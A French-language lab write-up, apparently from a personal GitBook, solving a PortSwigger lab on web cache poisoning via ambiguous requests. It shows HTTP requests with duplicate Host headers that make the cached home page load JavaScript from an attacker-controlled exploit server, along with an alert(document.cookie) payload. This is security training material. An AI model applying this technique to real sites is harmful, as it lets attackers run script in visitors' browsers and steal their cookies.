---
icon: globe
---

# Empoisonnement du cache Web via requêtes ambiguës

### Web cache poisoning via ambiguous requests

{% embed url="https://portswigger.net/web-security/host-header/exploiting/lab-host-header-web-cache-poisoning-via-ambiguous-requests" %}

**Description du laboratoire**

Ce laboratoire est vulnérable à un **empoisonnement du cache Web** en raison de divergences dans la manière dont le **système de cache** et le **serveur back-end** interprètent des requêtes ambiguës.\
Un utilisateur légitime visite régulièrement la page d’accueil du site.

**Objectif :**\
Empoisonner le cache afin que la page d’accueil exécute `alert(document.cookie)` dans le navigateur de la victime.

**Observation initiale**

* Les réponses HTTP contiennent un en-tête indiquant un **âge du cache de 30 secondes** (`Age: 30`), confirmant l’utilisation d’un mécanisme de cache.
* Le comportement du serveur varie selon la structure de la requête, notamment au niveau de l’en-tête `Host`.

<figure><img src="../../.gitbook/assets/{5232B863-E49B-4E10-8B83-FBFB200598F6}.png" alt=""><figcaption></figcaption></figure>

**Test avec un Host invalide**

En modifiant l’en-tête `Host` avec une valeur inexistante :

```http
Host: wfwfkowf.com
```

La réponse renvoyée est une erreur de type _Gateway Timeout_, indiquant que le serveur tente de résoudre cette valeur :

{% code overflow="wrap" %}
```html
<html>
    <head>
        <title>
            Server Error: Gateway Timeout
        </title>
    </head>
    <body>
        <h1>
            Server Error: Gateway Timeout (1) connecting to wfwfkowf.com
        </h1>
    </body>
</html>
```
{% endcode %}

Cette approche est bloquée et n’est donc pas exploitable directement

<figure><img src="../../.gitbook/assets/{105A788A-5ED4-4E9B-BC06-EB543BBC96B7}.png" alt=""><figcaption></figcaption></figure>

**Utilisation de deux en-têtes Host**

En envoyant **deux en-têtes `Host` dans la même requête** :

```http
Host: 0a7600890341e19d80ad0d880001003c.h1-web-security-academy.net
Host: test.com
```

* L’application répond normalement.
* La valeur du **second Host** est reflétée dans la ressource chargée côté client (par exemple dans un attribut `src`).

<figure><img src="../../.gitbook/assets/{BF64614C-FCEF-4BAA-A329-083C1193419E}.png" alt=""><figcaption></figcaption></figure>

Cela révèle une **interprétation incohérente** entre le cache et le back-end

**Préparation de la charge utile**

Sur le serveur d’exploitation, un fichier JavaScript est créé :

/resources/js/tracking.js

Contenu :

```javascript
alert(document.cookie);
```

<figure><img src="../../.gitbook/assets/{2DC4AD49-6C97-43E6-A6F7-608EA00968E0}.png" alt=""><figcaption></figcaption></figure>

**Empoisonnement du cache**

Une nouvelle requête est envoyée avec deux en-têtes `Host`, le second pointant vers le serveur d’exploitation :

```http
Host: 0a7600890341e19d80ad0d880001003c.h1-web-security-academy.net
Host: exploit-0a78008803c6e19880480c08010e0021.exploit-server.net
```

* Le back-end accepte la requête.
* Le cache enregistre la réponse empoisonnée.

<figure><img src="../../.gitbook/assets/{50E2AB8C-BBDF-4DFB-B1B7-295DDAD37EB9}.png" alt=""><figcaption></figcaption></figure>

La page d’accueil référence désormais le script JavaScript hébergé sur le serveur de l’attaquant.

<figure><img src="../../.gitbook/assets/{95B67D8D-6F06-4037-BBF6-CF03A3C05949}.png" alt="" width="545"><figcaption></figcaption></figure>
